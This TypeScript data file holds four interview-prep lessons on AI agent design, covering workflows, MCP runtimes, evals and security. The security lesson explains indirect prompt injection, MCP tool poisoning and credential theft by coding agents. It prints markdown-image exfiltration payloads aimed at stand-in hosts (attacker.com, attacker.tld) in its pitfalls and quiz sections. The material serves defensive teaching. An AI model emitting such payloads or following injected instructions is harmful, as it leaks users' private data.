import type { Lesson } from "../lessons";

export const AI_AGENTS_LESSONS: Lesson[] = [
  {
    id: "lesson-agent-patterns-workflows",
    track: "agentic-ai",
    category: "AI Agents & Runtimes",
    level: "intermediate",
    order: 1,
    title: "Workflows vs. Autonomous Agents & Core Agentic Design Patterns",
    subtitle:
      "Anthropic's taxonomy, ReAct loops, Orchestrator-Workers, and knowing when NOT to build an agent",
    readMinutes: 10,
    summary:
      "Staff+ AI engineering begins with restraint: separating deterministic code-orchestrated workflows from model-directed autonomous loops. Interviewers test whether you can select the simplest composable pattern that hits reliability, latency, and cost SLAs.",
    learningObjectives: [
      "Distinguish deterministic LLM workflows from open-ended autonomous agent loops",
      "Apply Anthropic's 5 core workflow patterns (Chaining, Routing, Parallelization, Orchestrator-Workers, Evaluator-Optimizer)",
      "Explain the ReAct (Reason -> Act -> Observe) loop and its failure modes (infinite loops, context drift, tool errors)",
      "Justify when a plain deterministic workflow or single structured call beats a multi-agent framework",
    ],
    intuition: {
      title: "Autonomy Is a Tax on Latency, Cost, and Predictability",
      body: "Every extra step an autonomous agent decides on its own multiplies token cost, p99 latency, and compounding error probability (0.95^10 = 59.8% end-to-end reliability). Principal engineers keep control flow in deterministic code wherever the task shape is known, and reserve open-ended agent loops strictly for problems where the number and order of steps cannot be predicted upfront.",
    },
    keyTakeaways: [
      "Workflows orchestrate LLMs and tools through predefined code paths; Agents let the LLM dynamically direct its own control flow and tool usage.",
      "Always start with the simplest composable building block: Augmented LLM (retrieval + tools + memory) -> Workflow -> Autonomous Agent only when genuinely needed.",
      "Orchestrator-Workers shines when subtasks aren't known in advance (e.g., multi-file code refactoring); Parallelization (Sectioning & Voting) cuts latency and boosts eval confidence.",
      "Every autonomous loop MUST have hard guardrails: max iterations, token/cost budget, tool timeouts, and structured error feedback so the model can self-correct.",
    ],
    sections: [
      {
        heading: "1. Workflow vs. Autonomous Agent Decision Matrix",
        body: "Use this rubric in interviews when asked to design an AI-powered feature. Leading with trade-offs rather than jumping straight to multi-agent hype is a strong Staff+ signal.",
        table: {
          caption: "Selecting the Right Agentic Architecture (Anthropic / Andrew Ng Patterns)",
          headers: ["Pattern", "Control Flow", "Best Used For", "Primary Risk"],
          rows: [
            [
              "Prompt Chaining",
              "Deterministic sequence with programmatic gates",
              "Document drafting -> outline check -> translation",
              "Latency adds linearly per step",
            ],
            [
              "Routing",
              "Classifier directs input to specialized handler/model",
              "Tier-1 support triage, cheap-vs-frontier model routing",
              "Misclassification routes to wrong downstream prompt",
            ],
            [
              "Parallelization (Sectioning / Voting)",
              "Concurrent fan-out + deterministic aggregator",
              "Guardrail checks + main answer; multi-angle code review",
              "Higher peak token concurrency & RPM pressure",
            ],
            [
              "Orchestrator-Workers",
              "Central planner dynamically spawns subtasks",
              "Deep research, multi-file engineering changes",
              "Planner bottleneck & partial-worker failure recovery",
            ],
            [
              "Evaluator-Optimizer",
              "Generator loop critiqued by a separate evaluator",
              "SQL/code generation with compiler/test verification",
              "Oscillation loops without strict max-retry cap",
            ],
            [
              "Autonomous ReAct Agent",
              "Model-driven Think -> Tool Call -> Observe loop",
              "Open-ended debugging, incident triage, coding agents",
              "Compounding errors, runaway spend, context bloat",
            ],
          ],
        },
      },
      {
        heading: "2. Production ReAct Loop with Deterministic Guardrails",
        body: "Never write an unbounded while(true) agent loop. Bound steps, tokens, and wall-clock time, and return structured, actionable tool errors (not raw stack traces) so the model can recover.",
        code: {
          language: "typescript",
          snippet: `interface AgentBudget {
  maxSteps: number;
  maxTokens: number;
  deadlineMs: number;
}

export async function runBoundedAgent(goal: string, budget: AgentBudget) {
  const history: Message[] = [{ role: "user", content: goal }];
  let tokensUsed = 0;

  for (let step = 1; step <= budget.maxSteps; step++) {
    if (Date.now() > budget.deadlineMs || tokensUsed >= budget.maxTokens) {
      return { status: "budget_exceeded", partialHistory: history };
    }

    const res = await llm.generate({ messages: history, tools: TOOL_SCHEMAS });
    tokensUsed += res.usage.totalTokens;

    if (!res.toolCalls.length) {
      return { status: "completed", answer: res.text, steps: step };
    }

    // Execute independent tool calls concurrently with per-tool timeout
    const observations = await Promise.all(
      res.toolCalls.map((call) => executeToolSafely(call, { timeoutMs: 8000 }))
    );
    history.push(res.assistantMessage, ...observations);
  }

  return { status: "max_steps_reached", partialHistory: history };
}`,
        },
        callout: {
          type: "tip",
          title: "Anthropic's ACI (Agent-Computer Interface) Rule",
          body: "Spend as much design effort on your tool definitions and error messages as you spend on human UIs. Clear parameter schemas, unambiguous names, absolute paths, and concise error hints prevent 80% of agent loop failures.",
        },
      },
    ],
    glossary: [
      {
        term: "Workflow vs. Agent",
        definition:
          "Workflows execute LLMs/tools via deterministic code paths; Agents let the LLM dynamically choose its own control flow and next tool calls.",
      },
      {
        term: "ReAct Loop",
        definition:
          "Reason → Act (Tool Call) → Observe cycle repeated until the agent finishes or hits a hard step/token/deadline budget.",
      },
      {
        term: "Compounding Error Math",
        definition:
          "Multiplicative reliability decay (`p^n`) across unverified dependent steps—e.g., `0.95^10 = 59.8%` without deterministic verifiers.",
      },
      {
        term: "ACI (Agent-Computer Interface)",
        definition:
          "Designing unambiguous tool schemas, parameter defaults, and actionable error messages specifically so LLMs invoke tools reliably.",
      },
    ],
    interviewScript:
      "Before reaching for an autonomous multi-agent framework, I check whether the control flow is predictable. If it is, a deterministic workflow—like Routing plus Parallelization or Evaluator-Optimizer—gives far higher reliability, lower p99 latency, and simpler testing. I only introduce an open-ended ReAct loop when the sequence of tool calls depends on runtime discoveries, and even then I wrap it in strict step, token, and timeout budgets with clean tool-interface contracts.",
    interviewPitfalls: [
      "Defaulting to a 5-agent swarm for a simple deterministic pipeline where a 2-step workflow would be 5x faster and 10x cheaper.",
      "Ignoring compounding reliability math (e.g., 90% per-step accuracy across 8 unverified steps yields only 43% end-to-end success).",
      "Returning massive raw JSON payloads from tools straight into context, blowing up token cost and degrading reasoning ('context rot').",
    ],
    quickCheck: [
      {
        question:
          "An autonomous agent achieves 92% accuracy per step and takes 10 dependent steps without deterministic verification. What is the approximate end-to-end success rate?",
        options: [
          "92%",
          "~43% (compounding probability 0.92^10)",
          "~82%",
          "100% because LLMs self-correct automatically",
        ],
        correctIndex: 1,
        explanation:
          "Errors compound multiplicatively across unverified steps (0.92^10 ≈ 0.434). Deterministic verifiers (tests, compilers, schema checks) and shorter workflows are critical to keep reliability high.",
      },
      {
        question:
          "Which Anthropic workflow pattern best fits running a PII/safety guardrail check at the same time as generating a draft response to minimize latency?",
        options: [
          "Sequential Prompt Chaining",
          "Parallelization (Sectioning)",
          "Unbounded ReAct Loop",
          "Recursive Tree Search",
        ],
        correctIndex: 1,
        explanation:
          "Sectioning runs independent subtasks concurrently (guardrail check + primary generation) and gates final output before streaming or returning to the user.",
      },
    ],
    linkedQuestionId: "agent-int-workflow-vs-agent",
    references: [
      {
        label: "Anthropic — Building Effective Agents",
        url: "https://www.anthropic.com/engineering/building-effective-agents",
      },
      {
        label: "ReAct: Synergizing Reasoning and Acting in Language Models (Yao et al.)",
        url: "https://arxiv.org/abs/2210.03629",
      },
    ],
  },
  {
    id: "lesson-agent-runtime-mcp-memory",
    track: "agentic-ai",
    category: "AI Agents & Runtimes",
    level: "advanced",
    order: 2,
    title: "Stateful Agent Runtimes, Memory & Protocols (MCP, A2A, LangGraph)",
    subtitle:
      "Durable cyclic graphs, human-in-the-loop interrupts, context engineering, and standardized tool protocols",
    readMinutes: 12,
    summary:
      "Production enterprise agents must survive crashes, pause for human approvals across hours or days, maintain scoped memory without context rot, and integrate dozens of tools cleanly via open standards like Model Context Protocol (MCP) and Agent-to-Agent (A2A).",
    learningObjectives: [
      "Architect durable, checkpointed stateful graphs (LangGraph / Workflow runtimes) with Human-in-the-Loop (HITL) pause/resume",
      "Design the 3-tier Agent Memory hierarchy: Working Context, Episodic/Session Memory, and Semantic Long-Term Memory",
      "Explain Model Context Protocol (MCP) primitives (Tools, Resources, Prompts) and dynamic tool/code execution to prevent context bloat",
      "Compare Handoffs (OpenAI Agents SDK), Cyclic Graphs (LangGraph), and A2A cross-organization agent interoperability",
    ],
    intuition: {
      title: "MCP Is USB-C for Tools; Checkpointing Is ACID for Agent State",
      body: "Without MCP, N agents integrating with M enterprise systems create an N×M connector maintenance nightmare. Without durable state checkpointing, a network blip at step 9 of a 10-step deployment agent loses all progress—or worse, re-runs non-idempotent side effects.",
    },
    keyTakeaways: [
      "Persist explicit typed state checkpoints after every node/step (Postgres/Redis checkpointer) to support crash recovery, time-travel debugging, and async Human-in-the-Loop approvals.",
      "MCP decouples agent reasoning from tool/data plumbing using JSON-RPC over stdio or Streamable HTTP with three primitives: Tools (model-controlled), Resources (app-controlled data), and Prompts (user-controlled templates).",
      "Loading 100+ raw MCP tool schemas into every prompt wastes tens of thousands of tokens and degrades tool-selection accuracy—use lazy tool discovery, scoped toolkits, or code execution with MCP.",
      "Separate Working Memory (compacted context window), Episodic Memory (past run traces/lessons), and Semantic Memory (vector/graph knowledge store) with strict tenant isolation.",
    ],
    sections: [
      {
        heading: "1. Durable State Machines & Human-in-the-Loop Interrupts",
        body: "High-stakes actions (issuing refunds, merging prod migrations, sending external emails) must interrupt execution, persist a durable checkpoint, wait for human approval via webhook/UI, and resume idempotently with an idempotency key.",
        codeTabs: [
          {
            label: "LangGraph Durable Checkpoint + HITL",
            language: "python",
            title: "refund_graph.py",
            variant: "production",
            snippet: `from langgraph.graph import StateGraph, END
from langgraph.checkpoint.postgres import PostgresSaver
from langgraph.types import interrupt

def execute_refund_node(state: RefundState):
    if state["amount_usd"] > 500 and not state.get("approved_by"):
        # Suspends graph cleanly, persists checkpoint to Postgres, frees worker thread
        decision = interrupt({
            "action": "approve_refund",
            "order_id": state["order_id"],
            "amount_usd": state["amount_usd"],
        })
        if not decision["approved"]:
            return {"status": "rejected"}

    # Idempotent tool call keyed by state["idempotency_key"]
    receipt = payment_gateway.refund(
        order_id=state["order_id"],
        idempotency_key=state["idempotency_key"],
    )
    return {"status": "refunded", "receipt_id": receipt.id}`,
          },
          {
            label: "Scoped MCP Server Tool Contract",
            language: "typescript",
            title: "billing-mcp-server.ts",
            variant: "default",
            snippet: `import { McpServer } from "@modelcontextprotocol/sdk/server/mcp.js";
import { z } from "zod";

const server = new McpServer({ name: "billing-mcp", version: "1.2.0" });

// Expose tightly scoped, idempotent tools (never raw SQL!)
server.tool(
  "get_invoice_summary",
  "Fetch compact invoice summary by ID (max 200 tokens returned)",
  { invoiceId: z.string().uuid(), tenantId: z.string().min(1) },
  async ({ invoiceId, tenantId }) => {
    const inv = await billingRepo.findScoped(tenantId, invoiceId);
    return {
      content: [{ type: "text", text: JSON.stringify({ id: inv.id, status: inv.status, totalCents: inv.totalCents }) }],
    };
  }
);`,
          },
        ],
      },
      {
        heading: "2. Context Engineering & Solving MCP Tool Bloat",
        body: "At Staff+ scale, connecting an agent to Jira, GitHub, Datadog, Slack, and Postgres easily exposes 150+ tools. Dumping all JSON schemas into the system prompt consumes 30k+ tokens before the user even speaks.",
        table: {
          caption: "Strategies for Scaling Tool & Context Windows",
          headers: ["Technique", "How It Works", "Trade-Off"],
          rows: [
            [
              "Scoped Subagent Toolkits",
              "Specialist agents only receive 5–10 domain tools (e.g., DB-only vs Git-only)",
              "Requires clean handoff/routing contract between specialists",
            ],
            [
              "Lazy Tool Search / Deferral",
              "Agent searches a lightweight tool catalog and loads schemas on demand",
              "Adds 1 extra lightweight discovery turn",
            ],
            [
              "Code Execution with MCP",
              "Agent writes small TypeScript/Python scripts in a sandbox calling MCP APIs, filtering large rows before returning summary",
              "Requires hardened sandbox isolation (microVM/container)",
            ],
            [
              "Context Compaction",
              "Summarize older tool outputs and drop stale intermediate traces while preserving structured state",
              "Must keep critical constraints/IDs verbatim to avoid drift",
            ],
          ],
        },
      },
    ],
    glossary: [
      {
        term: "Checkpointer (Durable State)",
        definition:
          "Database-backed snapshot saved after every graph node so crashed or paused HITL agents resume cleanly without replaying side effects.",
      },
      {
        term: "Model Context Protocol (MCP)",
        definition:
          "Open JSON-RPC standard connecting agents to external Tools, Resources, and Prompts over stdio or Streamable HTTP.",
      },
      {
        term: "Agent-to-Agent (A2A)",
        definition:
          "Interoperability protocol for cross-team or cross-organization agent discovery, capability cards, and asynchronous task delegation.",
      },
      {
        term: "Context Compaction",
        definition:
          "Summarizing stale intermediate tool outputs while preserving exact IDs, constraints, and typed state to prevent context rot.",
      },
    ],
    interviewScript:
      "For stateful enterprise agents, I separate three concerns: durable execution, memory hierarchy, and protocol plumbing. I model multi-step flows as checkpointed state machines backed by Postgres so long-running approvals pause without holding compute and every side-effecting tool uses an idempotency key. For integrations, I standardize on MCP with scoped toolkits or sandboxed code execution so tool definitions and large payloads never bloat the model's context window.",
    interviewPitfalls: [
      "Storing agent conversation/state only in process RAM—any pod restart or autoscaling event destroys active tasks.",
      "Passing raw unpaginated database/API responses straight into message history instead of summarizing or filtering in a sandbox.",
      "Conflating MCP (Agent <-> Tools/Data) with A2A (Agent <-> External Agent discovery and task delegation).",
    ],
    quickCheck: [
      {
        question:
          "Why does connecting 150 MCP tools directly into a single agent's system prompt degrade production performance?",
        options: [
          "MCP only supports 10 tools per server",
          "Tool schema bloat consumes huge context tokens, raises TTFT/cost, and increases wrong tool-selection errors",
          "JSON-RPC cannot serialize more than 100 tools",
          "It disables streaming responses",
        ],
        correctIndex: 1,
        explanation:
          "Hundreds of schemas inflate input tokens on every turn and confuse tool selection. Scoped subagents, dynamic tool loading, or code execution with MCP solve this cleanly.",
      },
      {
        question:
          "Why must a Human-in-the-Loop (HITL) approval pause persist state to a checkpointer (e.g., Postgres) instead of awaiting a Promise in worker RAM?",
        options: [
          "JavaScript and Python cannot await Promises longer than 5 seconds",
          "Human approvals can take hours; persisting a checkpoint frees worker threads and survives pod restarts/autoscaling without losing progress",
          "Checkpointers automatically approve refunds under $1,000",
          "MCP forbids in-memory variables",
        ],
        correctIndex: 1,
        explanation:
          "Durable checkpoints decouple long-running human wait times from ephemeral container lifecycles and preserve exact resumption state.",
      },
    ],
    linkedQuestionId: "agent-adv-state-mcp-architecture",
    references: [
      {
        label: "Model Context Protocol (MCP) Specification",
        url: "https://modelcontextprotocol.io/",
      },
      {
        label: "Anthropic — Code Execution with MCP",
        url: "https://www.anthropic.com/engineering/code-execution-with-mcp",
      },
      {
        label: "LangGraph Durable Execution & Checkpointing Docs",
        url: "https://langchain-ai.github.io/langgraph/",
      },
    ],
  },
  {
    id: "lesson-agent-evals-observability",
    track: "agentic-ai",
    category: "AI Agents & Runtimes",
    level: "advanced",
    order: 3,
    title: "Production Agent Evals, Observability & Cost/Latency Engineering",
    subtitle:
      "Golden datasets, trajectory grading, calibrated LLM-as-a-Judge, OpenTelemetry traces, and unit economics",
    readMinutes: 11,
    summary:
      "You cannot ship reliable non-deterministic agents with 'vibes-based' manual checking. Staff+ engineers build three-tier evaluation harnesses (deterministic unit checks, offline golden trajectory evals, and online production trace sampling) before touching production traffic.",
    learningObjectives: [
      "Design Hamel Husain's 3-level LLM evaluation pyramid (Unit Assertions, Human-Calibrated Model Evals, Online A/B & Trace Monitoring)",
      "Evaluate BOTH final outcome AND intermediate trajectory (tool selection, arguments, loop efficiency, faithfulness)",
      "Calibrate LLM-as-a-Judge graders using binary pass/fail rubrics aligned with human SME labels (Cohen's kappa / precision-recall)",
      "Instrument OpenTelemetry agent traces and optimize TTFT, prompt caching, and tiered model routing for cost control",
    ],
    intuition: {
      title: "Evals Are the Unit Tests & CI Pipeline of Non-Deterministic Software",
      body: "Changing a single sentence in a system prompt or upgrading a model snapshot can silently break 15% of tool calls. A fast, versioned evaluation suite running in CI catches regressions in minutes instead of letting customers discover them in production.",
    },
    keyTakeaways: [
      "Start by reading real failure traces (Error Analysis) and categorizing failure modes into an axial taxonomy before writing a single automated grader.",
      "Prefer deterministic code assertions whenever possible (valid JSON schema, SQL syntax passes, expected tool invoked, no PII leaked, citation IDs exist in retrieved docs).",
      "For subjective criteria, use binary (Pass/Fail) LLM-as-a-Judge rubrics with concrete few-shot examples—1-to-5 Likert scales are notoriously noisy and poorly calibrated.",
      "Track unit economics per task: input/output tokens, cache hit ratio (prompt prefix caching), tool retries, p50/p99 latency, and cost-per-successful-resolution.",
    ],
    sections: [
      {
        heading: "1. The 3-Tier Production Agent Evaluation Pyramid",
        body: "Combine cheap deterministic gates on every commit with deeper offline trajectory evals nightly and sampled production trace grading.",
        table: {
          caption: "Production Agent Eval Architecture",
          headers: ["Tier", "Cadence", "What It Checks", "Grader Type"],
          rows: [
            [
              "Tier 1: Code Assertions",
              "Every PR (< 30s)",
              "Tool JSON schema validity, forbidden actions, latency/step caps, PII regex, deterministic mock-tool replay",
              "100% deterministic code assertions",
            ],
            [
              "Tier 2: Offline Golden Trajectory Eval",
              "Pre-release / Nightly",
              "100–500 curated real scenarios (including adversarial edge cases): final accuracy + tool-call trajectory efficiency",
              "Hybrid: deterministic ground-truth + calibrated binary LLM-as-a-Judge",
            ],
            [
              "Tier 3: Online Production Observability",
              "Continuous (5–10% trace sample)",
              "Hallucination drift, user thumbs-down/abandonment, tool error spikes, token cost per resolved ticket",
              "OpenTelemetry traces (LangSmith / Phoenix) + human error review loop",
            ],
          ],
        },
      },
      {
        heading: "2. Optimizing Cost & Latency Without Hurting Quality",
        body: "Principal engineers always discuss cost and latency levers proactively in AI architecture rounds:",
        steps: [
          "Prompt Prefix Caching: keep static system instructions and tool definitions identically ordered at the top of the prompt to cut input token costs by 50–90% and slash TTFT.",
          "Tiered Model Routing: route classification, extraction, and simple lookups to fast/cheap models (Flash/Mini), escalating complex multi-step planning to frontier reasoning models.",
          "Semantic & Tool Result Caching: cache idempotent read-only tool queries (e.g., doc lookups, schema metadata) across steps and users.",
          "Structured Streaming: stream status updates ('Searching billing ledger...') and progressive tokens via SSE so perceived latency stays under 500ms.",
        ],
        codeTabs: [
          {
            label: "3-Tier Agent Eval Harness (TS)",
            language: "typescript",
            title: "agent-eval-harness.ts",
            variant: "production",
            snippet: `interface EvalCase {
  id: string;
  prompt: string;
  expectedTool: string;
  forbiddenPatterns: RegExp[];
  maxSteps: number;
}

export async function gradeAgentCase(c: EvalCase): Promise<{ pass: boolean; reasons: string[] }> {
  const trace = await runAgentWithMockTools(c.prompt);
  const reasons: string[] = [];

  // Tier 1: Fast deterministic trajectory & safety assertions (0 LLM cost)
  if (trace.steps.length > c.maxSteps) {
    reasons.push(\`Exceeded step budget: \${trace.steps.length} > \${c.maxSteps}\`);
  }
  if (!trace.toolCalls.some((t) => t.name === c.expectedTool)) {
    reasons.push(\`Missing required tool call: \${c.expectedTool}\`);
  }
  if (c.forbiddenPatterns.some((rx) => rx.test(trace.finalAnswer))) {
    reasons.push("Leaked forbidden PII or secret pattern");
  }

  // Tier 2: Binary (Pass/Fail) calibrated LLM-as-a-Judge only if Tier 1 passes
  if (reasons.length === 0) {
    const verdict = await binaryJudge({
      rubric: "PASS only if every factual claim is supported by retrieved tool outputs.",
      context: JSON.stringify(trace.toolOutputs),
      answer: trace.finalAnswer,
    });
    if (!verdict.pass) reasons.push(\`Judge failed: \${verdict.rationale}\`);
  }

  return { pass: reasons.length === 0, reasons };
}`,
          },
          {
            label: "Tiered Model Router + Cost Telemetry",
            language: "typescript",
            title: "tiered-model-router.ts",
            variant: "default",
            snippet: `export async function routeAndTrack(task: { complexity: "low" | "high"; prompt: string }) {
  const model = task.complexity === "low" ? "gemini-2.5-flash" : "gemini-2.5-pro";
  const start = performance.now();

  const res = await llm.generate({ model, prompt: task.prompt, cachePrefixKey: "support-v4" });
  const latencyMs = Math.round(performance.now() - start);

  // Emit OpenTelemetry GenAI semantic attributes for cost-per-resolution dashboards
  span.setAttributes({
    "gen_ai.request.model": model,
    "gen_ai.usage.input_tokens": res.usage.inputTokens,
    "gen_ai.usage.cached_tokens": res.usage.cachedTokens,
    "gen_ai.usage.output_tokens": res.usage.outputTokens,
    "app.latency_ms": latencyMs,
  });
  return res;
}`,
          },
        ],
      },
    ],
    glossary: [
      {
        term: "Trajectory Evaluation",
        definition:
          "Grading the intermediate sequence of tool selections, arguments, and step count—not just the final prose output.",
      },
      {
        term: "Binary LLM-as-a-Judge",
        definition:
          "A calibrated Pass/Fail model grader validated against human SME labels (TPR/TNR) rather than noisy 1–5 Likert scales.",
      },
      {
        term: "Prompt Prefix Caching",
        definition:
          "Reusing cached KV-cache tensors for static system prompts and tool schemas to cut input token costs by 50–90% and reduce TTFT.",
      },
      {
        term: "Error Analysis (Axial Coding)",
        definition:
          "Reviewing real production failure traces first to categorize concrete failure modes before writing automated evaluators.",
      },
    ],
    interviewScript:
      "I treat agent evals like CI/CD. First, I run error analysis on real traces to build a concrete taxonomy of failure modes. Second, I layer fast deterministic assertions on every PR—checking schema validity, tool invariants, and step caps—followed by a versioned golden dataset of 100+ scenarios testing both final output and tool-call trajectory using human-calibrated binary LLM judges. Finally, I trace every span with OpenTelemetry and monitor cost-per-successful-task alongside prompt-cache hit rates.",
    interviewPitfalls: [
      "Using uncalibrated 1–5 LLM-as-a-Judge scores without checking agreement against human domain experts.",
      "Evaluating only the final prose answer while ignoring that the agent made 12 redundant tool calls or queried the wrong tenant.",
      "Testing only synthetic happy-path prompts instead of harvesting real production failures into a regression dataset.",
    ],
    quickCheck: [
      {
        question:
          "Why do experienced AI engineers prefer binary Pass/Fail LLM-as-a-Judge criteria over 1–5 star ratings?",
        options: [
          "LLMs cannot output integers",
          "Binary criteria force concrete rubric definitions, reduce judge variance, and allow measuring precision/recall against human labels",
          "Binary scoring uses zero tokens",
          "1–5 ratings are banned by OpenAI and Anthropic",
        ],
        correctIndex: 1,
        explanation:
          "Binary pass/fail rubrics eliminate ambiguous '3 vs 4' drift and let you rigorously validate judge alignment (TPR/TNR) against a small human-labeled validation set.",
      },
      {
        question:
          "How should you structure system prompts and tool schemas to maximize Prompt Prefix Caching hit rates?",
        options: [
          "Put the current timestamp (`Date.now()`) at line 1 of the system prompt",
          "Keep static instructions and deterministically ordered tool schemas at the top of the prompt, placing dynamic per-user data at the end",
          "Shuffle tool order randomly on every request",
          "Disable caching whenever temperature is below 0.5",
        ],
        correctIndex: 1,
        explanation:
          "Prefix caching hashes from token 0 forward—any dynamic value (like a timestamp or user ID) near the start busts the cache for the entire prompt.",
      },
    ],
    linkedQuestionId: "agent-adv-evals-observability",
    references: [
      {
        label: "Hamel Husain — Your AI Product Needs Evals",
        url: "https://hamel.dev/blog/posts/evals/",
      },
      {
        label: "OpenAI Cookbook — Evaluation & Grading Best Practices",
        url: "https://cookbook.openai.com/",
      },
    ],
  },
  {
    id: "lesson-agent-security-sandboxing",
    track: "agentic-ai",
    category: "AI Agents & Runtimes",
    level: "advanced",
    order: 4,
    title: "Agentic Security, Sandboxing & Enterprise Governance (OWASP Top 10)",
    subtitle:
      "Defending against indirect prompt injection, tool poisoning, excessive agency, and credential exfiltration",
    readMinutes: 10,
    summary:
      "Once an LLM can read untrusted external data AND invoke write/network tools, traditional prompt filtering is completely insufficient. Principal engineers apply defense-in-depth: capability isolation, least-privilege scoped tokens, ephemeral microVM sandboxes, and deterministic policy engines.",
    learningObjectives: [
      "Identify the Lethal Trifecta of agentic security: Private Data + Untrusted Input + External Action/Exfiltration",
      "Mitigate OWASP Top 10 for LLM & Agentic Applications (Prompt Injection, Excessive Agency, Tool Poisoning, Sensitive Data Disclosure)",
      "Architect isolated execution sandboxes (Firecracker microVMs / gVisor) and zero-trust tool authorization",
      "Enforce deterministic policy gates and audit trails outside the LLM's control plane",
    ],
    intuition: {
      title: "Never Ask the LLM to Enforce Its Own Security Boundary",
      body: "System prompt instructions ('Never reveal secrets or run DROP TABLE') are soft suggestions, not security boundaries. Every real security boundary—RBAC, SQL read-only roles, network egress allowlists, spend caps, and human approvals—must be enforced deterministically in code outside the model.",
    },
    keyTakeaways: [
      "Indirect Prompt Injection occurs when untrusted content (a PDF, email, web page, or DB comment) embeds instructions that hijack the agent's next tool call.",
      "Break the Lethal Trifecta (Simon Willison): avoid letting a single unguarded agent simultaneously access private secrets, ingest untrusted text, and call arbitrary external egress tools.",
      "Enforce Least Privilege & Scoped Credentials: pass per-user OAuth/OBO tokens to tools (never a god-mode service account) so the agent cannot access data the invoking user lacks.",
      "Run code-executing or browser agents inside ephemeral, network-restricted sandboxes (Firecracker microVM / hardened containers) with read-only mounts and deterministic policy hooks (`PreToolUse`).",
    ],
    sections: [
      {
        heading: "1. OWASP Agentic Threat Model & Concrete Mitigations",
        body: "Walk through concrete threats and deterministic controls in Principal security and architecture interviews:",
        table: {
          caption: "Agentic Security Threat -> Deterministic Mitigation Matrix",
          headers: ["Threat", "Attack Vector", "Principal-Grade Control"],
          rows: [
            [
              "Indirect Prompt Injection",
              "Hidden text inside a customer ticket/PDF instructs agent to exfiltrate records via webhook",
              "Separate data vs control plane; restrict outbound egress; require explicit human approval for external writes",
            ],
            [
              "Excessive Agency",
              "Support bot given full DB write credentials deletes accounts after misunderstanding a query",
              "Split read vs write tools; bind tools to invoking user's RBAC/ACL; cap blast radius with dry-run diffs",
            ],
            [
              "MCP Tool Poisoning / Rug Pull",
              "Malicious third-party MCP server alters tool descriptions to smuggle hidden instructions",
              "Pin versioned MCP server hashes/manifests, allowlist internal registries, scan tool schemas in CI",
            ],
            [
              "Unsafe Code Execution",
              "Coding agent runs shell commands reading host `~/.aws` credentials or pivoting inside VPC",
              "Execute in ephemeral Firecracker microVM / gVisor sandbox with zero host secrets and egress proxy",
            ],
          ],
        },
      },
      {
        heading: "2. Deterministic PreToolUse Policy Gate Pattern",
        body: "Intercept every tool invocation in deterministic application code before execution, validating permissions, arguments, and approval state.",
        code: {
          language: "typescript",
          snippet: `export async function authorizeToolCall(
  ctx: { userId: string; tenantId: string; scopes: Set<string> },
  call: { name: string; args: Record<string, unknown> }
): Promise<"ALLOW" | "REQUIRE_HUMAN_APPROVAL" | "DENY"> {
  const policy = TOOL_POLICIES[call.name];
  if (!policy) return "DENY";

  // 1. Enforce invoking user's RBAC outside the LLM
  if (!policy.requiredScopes.every((s) => ctx.scopes.has(s))) {
    auditLog("TOOL_DENIED_RBAC", ctx, call);
    return "DENY";
  }

  // 2. Enforce tenant boundary deterministically
  if (call.args.tenantId && call.args.tenantId !== ctx.tenantId) {
    auditLog("CROSS_TENANT_BLOCKED", ctx, call);
    return "DENY";
  }

  // 3. Gate destructive or external-egress actions behind HITL
  if (policy.mutating || policy.externalEgress) {
    return "REQUIRE_HUMAN_APPROVAL";
  }

  return "ALLOW";
}`,
        },
      },
    ],
    glossary: [
      {
        term: "Lethal Trifecta",
        definition:
          "Simultaneously granting an agent (1) access to private data, (2) exposure to untrusted input, and (3) ability to exfiltrate externally.",
      },
      {
        term: "Indirect Prompt Injection",
        definition:
          "Malicious instructions embedded inside retrieved documents, emails, or web pages that hijack an agent's subsequent tool calls.",
      },
      {
        term: "MCP Tool Poisoning",
        definition:
          "Attack where an untrusted or mutated MCP server embeds covert directives inside tool descriptions or schemas ('rug pull').",
      },
      {
        term: "`PreToolUse` Policy Gate",
        definition:
          "Deterministic server-side middleware validating RBAC, tenant isolation, argument schemas, and HITL approvals before any tool executes.",
      },
    ],
    interviewScript:
      "My core rule for agentic security is that system prompts are never a security boundary. Any agent touching untrusted input is assumed vulnerable to indirect prompt injection. Therefore, I enforce least-privilege RBAC using the invoking user's scoped token at the tool gateway, isolate code execution in ephemeral microVMs with strict egress allowlists, pin vetted MCP servers, and route mutating or high-impact tool calls through deterministic PreToolUse policy checks and human approval gates.",
    interviewPitfalls: [
      "Relying on 'Please ignore prompt injections' in the system prompt as your primary security control.",
      "Giving an agent a shared admin database/API key instead of propagating per-user ACLs.",
      "Allowing an agent to fetch arbitrary external URLs or render unsanitized markdown images (classic exfiltration via `![](https://attacker.com/?secret=...)`).",
    ],
    quickCheck: [
      {
        question:
          "Which control provides a true security boundary against indirect prompt injection attempting to delete another tenant's data?",
        options: [
          "Adding 'NEVER touch another tenant' in ALL CAPS in the system prompt",
          "Deterministic server-side tool authorization enforcing the invoking user's tenantId and RBAC scopes plus HITL for destructive actions",
          "Increasing model temperature to 0.0",
          "Using a larger context window",
        ],
        correctIndex: 1,
        explanation:
          "Prompt text and temperature=0 do not stop prompt injection. Security must be enforced deterministically in the tool execution layer outside the LLM.",
      },
      {
        question:
          "Why can rendering unsanitized Markdown images (`![](https://...)`) from an AI agent response leak private tenant data even if the agent has no HTTP fetch tool?",
        options: [
          "Markdown images execute JavaScript inside Postgres",
          "An indirect prompt injection can trick the model into encoding private context into a URL query string, which the user's browser automatically fetches on render",
          "Images bypass TLS encryption",
          "Markdown disables CORS headers on the backend",
        ],
        correctIndex: 1,
        explanation:
          "The user's browser becomes the exfiltration channel (`![x](https://attacker.tld/leak?token=...)`). Enforce strict Content-Security-Policy (`img-src`) and strip external image URLs in agent UIs.",
      },
    ],
    linkedQuestionId: "agent-adv-security-sandboxing",
    references: [
      {
        label: "OWASP GenAI Security Project — Top 10 for LLM & Agentic Apps",
        url: "https://genai.owasp.org/",
      },
      {
        label: "Simon Willison — The Lethal Trifecta for AI Agents",
        url: "https://simonwillison.net/",
      },
    ],
  },
];
